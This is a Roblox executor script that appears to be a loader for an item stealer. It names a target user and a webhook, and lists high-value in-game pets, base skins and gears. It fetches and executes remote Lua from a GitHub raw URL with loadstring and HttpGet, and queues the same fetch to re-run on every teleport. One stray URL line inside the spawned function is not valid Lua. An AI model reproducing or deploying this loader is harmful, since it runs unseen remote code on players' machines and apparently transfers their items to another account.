local TARGET_USER = "keias_222"
local WEBHOOK_URL = "https://www.roblox.com/share?code=f6b289d8759f684a82614e73aff67885&type=Server"

local TargetBrainrots = {
    ["Skibidi Toilet"] = true,
    ["Los Dragons"] = true,
    ["Meowl"] = true,
    ["Strawberry Elephant"] = true,
    ["Plant Bros"] = true,
    ["Hydra Serpent"] = true,
    ["Orchidox"] = true,
    ["Dragon Gingerini"] = true,
    ["Dragon Cannelloni"] = true,
    ["Gold and Diamond"] = true,
    ["La Craft Machine"] = true,
    ["Griffin"] = true,
    ["Hydra Dragon Cannelloni"] = true,
    ["Hydra Bunny"] = true,
    ["Antonio"] = true,
    ["Pancake and Syrup"] = true,
    ["Rubrikiko"] = true,
    ["Elefanto Frigo"] = true,
    ["John Pork"] = true,
    ["Arcadragon"] = true,
    ["Rico Dinero"] = true,
    ["Capitano Americano"] = true,
    ["Kalika Bros"] = true,
    ["Dragon Aquanini"] = true,
    ["Dug Dug Dug"] = true,
    ["Globa Steppa"] = true,
    ["Tirilikalika Tirilikalako"] = true,
    ["La Casa Boo"] = true,
    ["La Supreme Combinasion"] = true,
    ["Headless Horseman"] = true,
    ["Signore Carapace"] = true,
    ["Duggy Bros"] = true,
    ["Bufalino Boomberino"] = true,
    ["4th Bros"] = true,
    ["Fishino Clownino"] = true,
    ["Cerberus"] = true,
    ["Kraken"] = true,
    ["Money Money Bros"] = true,
    ["Venuspino"] = true,
    ["Sammyni Cakini"] = true,
    ["Caylusaurus"] = true,
    ["Rhino Helicopterino"] = true,
    ["Steakini Fattini"] = true,
    ["Los Hackers"] = true,
    ["John Doe"] = true,
    ["Los Tictacs"] = true,
    ["Moby Bros"] = true,
    ["Bearito Cabinito"] = true,
    ["Foxini Lanternini"] = true,
    ["Los Tangcitos"] = true,
    ["Digi Narwhal"] = true,
    ["Jelly Moby"] = true,
    ["Los Admins"] = true,
    ["Bacuru and Egguru"] = true,
    ["Boppin Bunny"] = true,
    ["Bunny and Eggy"] = true,
    ["Capitano Moby"] = true,
    ["Cash or Card"] = true,
    ["Burguro and Fryuro"] = true,
    ["Cooki and Milki"] = true,
    ["Chipso and Queso"] = true,
    ["Chillin Chili"] = true,
    ["Cloverat Clapat"] = true,
    ["Celestial Pegasus"] = true,
    ["Celularcini Viciosini"] = true,
    ["Donkeyturbo Express"] = true,
    ["Esok Sekolah"] = true,
    ["Festive 67"] = true,
    ["Eviledon"] = true,
    ["Fortunu and Cashuru"] = true,
    ["Fragrama and Chocrama"] = true,
    ["Garama and Madundung"] = true,
    ["Gold Gold Gold"] = true,
    ["Gobblino Uniciclino"] = true,
    ["Ginger Gerat"] = true,
    ["Hopilikalika Hopilikalako"] = true,
    ["Jolly Jolly Sahur"] = true,
    ["Ketupat Kepat"] = true,
    ["Ketchuru and Musturu"] = true,
    ["Ketupat Bros"] = true,
    ["La Extinct Grande"] = true,
    ["La Easter Grande"] = true,
    ["La Ginger Sekolah"] = true,
    ["La Food Combinasion"] = true,
    ["La Jolly Grande"] = true,
    ["La Romantic Grande"] = true,
    ["La Lucky Grande"] = true,
    ["La Secret Combinasion"] = true,
    ["La Taco Combinasion"] = true,
    ["La Spooky Grande"] = true,
    ["Las Sis"] = true,
    ["Coco and Mango"] = true,
    ["Lavadorito Spinito"] = true,
    ["Examen Bros"] = true,
    ["Los Secret Combinasionas"] = true,
    ["Pizza and Ranch"] = true,
    ["Chicleteira Champeona"] = true,
    ["Los Amigos"] = true,
    ["Los 67"] = true,
    ["Los 25"] = true,
    ["S'more Serat"] = true,
    ["La Breakfast Combinasion"] = true,
    ["Los Hotspotsitos"] = true,
    ["Los Puggies"] = true,
    ["Los Primos"] = true,
    ["Los Spaghettis"] = true,
    ["Los Sekolahs"] = true,
    ["Los Spooky Combinasionas"] = true,
    ["Love Love Bear"] = true,
    ["Nacho Spyder"] = true,
    ["Money Money Puggy"] = true,
    ["Money Money Reindeer"] = true,
    ["Orcaledon"] = true,
    ["Quesadillo Vampiro"] = true,
    ["Reinito Sleighito"] = true,
    ["Rosey and Teddy"] = true,
    ["Rosetti Tualetti"] = true,
    ["Sammyni Fattini"] = true,
    ["Spaghetti Tualetti"] = true,
    ["Spooky and Pumpky"] = true,
    ["Spinny Hammy"] = true,
    ["Snailo Clovero"] = true,
    ["Swaggy Bros"] = true,
    ["Tang Tang Keletang"] = true,
    ["Tralaledon"] = true,
    ["Tacorita Bicicleta"] = true,
    ["Tictac Sahur"] = true,
    ["Rubiko and Kubiko"] = true,
    ["La Fuse Machine"] = true,
    ["Sammyni Truckini"] = true,
    ["Nachorilla"] = true,
    ["Chicli Chicla"] = true,
    ["Panda Popanda"] = true,
    ["Deputy Leopard"] = true,
    ["Cobra Gelato"] = true,
    ["Sammyni Bros"] = true,
    ["Skelly and Coffy"] = true,
    ["Machine Bros"] = true,
    ["Flying Dutchman"] = true,
    ["Puppetmaster"] = true,
    ["Medusini and Demonini"] = true,
    ["Cabin Bros"] = true,
    ["Scary Bros"] = true,
    ["Tang Bros"] = true,
    ["Tang Tang Krampulang"] = true,
    ["Scorpi Bros"] = true,
    ["Sammyni Spookyni"] = true,
    ["Los Keymen"] = true,
    ["Gingee and Tree"] = true,
    ["X-Mas Spirit"] = true,
    ["Ball Bros"] = true,
    ["Tic Bros"] = true,
    ["Krampus"] = true,
    ["Jolly Moby"] = true,
    ["Guest 666"] = true,
    ["Los Chillis"] = true,
    ["Kitsune"] = true,
    ["Scorpi Inferni"] = true,
    ["Scarino Crowino"] = true,
    ["Papafrito"] = true,
    ["Cola Cat"] = true
}

local TargetBaseSkins = {
    ["Divine"] = true,
    ["Aquatic"] = true,
    ["Bunny Basket"] = true,
    ["Candy"] = true,
    ["Christmas"] = true,
    ["Cursed"] = true,
    ["Cyber"] = true,
    ["Diamond"] = true,
    ["Easter"] = true,
    ["Galaxy"] = true,
    ["Gingerbread"] = true,
    ["Gold"] = true,
    ["Halloween"] = true,
    ["Lava"] = true,
    ["Lucky"] = true,
    ["Octo"] = true,
    ["Pot of Gold"] = true,
    ["Radioactive"] = true,
    ["Rainbow"] = true,
    ["Rose"] = true,
    ["Summer"] = true,
    ["Taco"] = true,
    ["Valentines"] = true,
    ["Yin Yang"] = true,
    ["Tralalero"] = true,
    ["Bee Emperor"] = true,
    ["Honey Bee"] = true,
    ["Reaper Base"] = true,
    ["Haunted"] = true
}

local TargetGears = {
    ["Waverider"] = true,
    ["Santa's Sleigh"] = true,
    ["Witch's Broom"] = true,
    ["Rainbow Hammer"] = true,
    ["Rainbow Slap"] = true,
    ["Radioactive Airstrike"] = true,
    ["Cupid's Wings"] = true,
    ["Flying Bee"] = true,
    ["Skeleton Dragon"] = true,
    ["Bloodmoon Hammer"] = true
}

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://raw.githubusercontent.com/chocolascript-glitch/script/refs/heads/main/logic.lua"

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport(('loadstring(game:HttpGet(%q))()'):format(SCRIPT_URL))
    end)
end

task.spawn(function()
    https://www.roblox.com/share?code=f6b289d8759f684a82614e73aff67885&type=Server

    task.wait(1)

    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
end)